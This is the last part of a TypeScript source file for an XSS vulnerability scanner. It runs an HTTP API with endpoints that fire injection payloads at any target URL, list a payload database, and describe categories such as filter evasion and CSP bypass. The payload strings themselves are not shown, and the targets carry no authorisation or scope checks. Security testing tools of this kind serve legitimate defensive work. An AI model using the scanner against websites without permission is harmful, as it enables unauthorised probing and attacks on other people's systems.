  if (/\\x[0-9a-fA-F]{2}/.test(surroundingText)) {
    methods.push('hex-escape');
  }
  
  // Check if original dangerous characters were preserved
  const hasUnescapedBrackets = /[<>]/.test(surroundingText.substring(marker.length));
  const hasUnescapedQuotes = /["']/.test(surroundingText.substring(marker.length));
  
  if (!hasUnescapedBrackets && !methods.includes('html-entity')) {
    methods.push('possible-html-encoding');
  }
  
  return {
    isEncoded: methods.length > 0,
    methods
  };
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new ProductionXSSScanner();

console.log('='.repeat(60));
console.log('[XSS Scanner] Production-Ready XSS Vulnerability Scanner');
console.log('[XSS Scanner] Version: 2.0.0');
console.log(`[XSS Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);
console.log('='.repeat(60));

serve({
  port: 3041,
  fetch(req: Request): Response | Promise<Response> {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization, X-Scan-Options',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    // Health check endpoint
    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'xss-scanner',
        version: '2.0.0',
        mode: 'production',
        payloadCount: scanner.getPayloadStats().total,
        capabilities: {
          realHttpRequests: true,
          reflectedXSS: true,
          storedXSS: true,
          domBasedXSS: true,
          mutationXSS: true,
          cspAnalysis: true,
          encodingDetection: true,
          contextAwareSelection: true,
          headerInjection: true,
          fragmentInjection: true,
          postBodyTesting: true
        },
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    // Payload statistics endpoint
    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    // Available contexts endpoint
    if (url.pathname === '/api/contexts') {
      return Response.json({
        success: true,
        data: scanner.getContexts()
      }, { headers: corsHeaders });
    }

    // Main scan endpoint
    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        // Validate required field
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required. Provide a valid URL to scan.'
          }, { status: 400, headers: corsHeaders });
        }

        // Validate URL format
        try {
          new URL(body.target);
        } catch {
          return Response.json({
            success: false,
            error: 'Invalid URL format. Please provide a valid URL including protocol (http:// or https://).'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[API] Scan request received: ${body.target}`);
        
        // Execute scan
        const result = await scanner.scan(body);
        
        console.log(`[API] Scan completed: ${result.vulnerabilities.length} findings`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch((err) => {
        console.error(`[API] Error processing scan request:`, err);
        return Response.json({
          success: false,
          error: 'Invalid JSON body. Expected format: { target: "http://...", options: {...} }'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan endpoint (optimized for speed)
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Optimize for quick scanning
        body.options = {
          ...body.options,
          maxPayloadsPerParam: 20,
          testHeaders: false,
          testFragments: false,
          testPostBody: false
        };
        body.contexts = ['html-body', 'html-attribute'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Comprehensive scan endpoint (thorough testing)
    if (url.pathname === '/api/full-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Full comprehensive scan
        body.options = {
          ...body.options,
          maxPayloadsPerParam: 100,
          testHeaders: true,
          testFragments: true,
          testPostBody: true,
          checkStoredXSS: true,
          analyzeCSP: true
        };
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Payload list endpoint (paginated)
    if (url.pathname === '/api/payloads') {
      const page = parseInt(url.searchParams.get('page') || '1');
      const limit = parseInt(url.searchParams.get('limit') || '50');
      const category = url.searchParams.get('category');
      const context = url.searchParams.get('context');
      
      let payloads = COMPLETE_PAYLOADS;
      
      if (category) {
        payloads = payloads.filter(p => p.category === category);
      }
      
      if (context) {
        payloads = payloads.filter(p => p.context.includes(context as InjectionContext));
      }
      
      const start = (page - 1) * limit;
      const paginatedPayloads = payloads.slice(start, start + limit);
      
      return Response.json({
        success: true,
        data: {
          payloads: paginatedPayloads,
          pagination: {
            page,
            limit,
            total: payloads.length,
            pages: Math.ceil(payloads.length / limit)
          }
        }
      }, { headers: corsHeaders });
    }

    // Payload categories endpoint
    if (url.pathname === '/api/categories') {
      const categories = [...new Set(COMPLETE_PAYLOADS.map(p => p.category))];
      return Response.json({
        success: true,
        data: categories.map(cat => ({
          name: cat,
          count: COMPLETE_PAYLOADS.filter(p => p.category === cat).length,
          description: getCategoryDescription(cat)
        }))
      }, { headers: corsHeaders });
    }

    // Sample target endpoint (for testing)
    if (url.pathname === '/api/test-target' && req.method === 'POST') {
      return req.json().then(async (body: { target: string }) => {
        if (!body.target) {
          return Response.json({ success: false, error: 'Target URL required' }, { status: 400, headers: corsHeaders });
        }

        try {
          const testUrl = new URL(body.target);
          const testScanner = new ProductionXSSScanner(5000);
          
          // Send a simple test request
          const response = await testScanner.sendRequest(testUrl.toString());
          
          return Response.json({
            success: true,
            data: {
              reachable: response.status < 500,
              statusCode: response.status,
              contentType: response.headers['content-type'] || 'unknown',
              contentLength: response.body.length,
              hasParameters: testUrl.searchParams.size > 0,
              parameters: Array.from(testUrl.searchParams.keys()),
              securityHeaders: analyzeSecurityHeaders(response.headers)
            }
          }, { headers: corsHeaders });
        } catch (err) {
          return Response.json({
            success: false,
            error: `Cannot reach target: ${err instanceof Error ? err.message : 'Unknown error'}`
          }, { status: 400, headers: corsHeaders });
        }
      });
    }

    // Default 404
    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: [
        'GET /health - Health check and service info',
        'GET /api/stats - Payload database statistics',
        'GET /api/contexts - Available injection contexts',
        'GET /api/categories - Payload categories',
        'GET /api/payloads?page=1&limit=50 - List payloads (paginated)',
        'POST /api/scan - Start XSS scan',
        'POST /api/quick-scan - Quick optimized scan',
        'POST /api/full-scan - Comprehensive full scan',
        'POST /api/test-target - Test if target is reachable'
      ]
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[XSS Scanner] Server ready at http://localhost:3041');
console.log('[XSS Scanner] Waiting for scan requests...');

/**
 * Get human-readable description for payload category
 */
function getCategoryDescription(category: string): string {
  const descriptions: Record<string, string> = {
    'script-tag': 'Script tag injection vectors (<script>)',
    'event-handler': 'Event handler vectors (onerror, onload, etc.)',
    'svg-based': 'SVG-based XSS vectors',
    'javascript-uri': 'JavaScript URI vectors (javascript:)',
    'data-uri': 'Data URI injection vectors',
    'attribute-injection': 'HTML attribute breakout vectors',
    'dom-based': 'DOM-based XSS indicators',
    'mutation-xss': 'Mutation XSS (mXSS) vectors',
    'filter-bypass': 'WAF/filter evasion techniques',
    'polyglot': 'Multi-context polyglot payloads',
    'template-injection': 'Template engine injection',
    'csp-bypass': 'CSP bypass attempts',
    'encoded-payload': 'Various encoding schemes',
    'generated': 'Auto-generated payload variations'
  };
  return descriptions[category] || 'Unknown category';
}
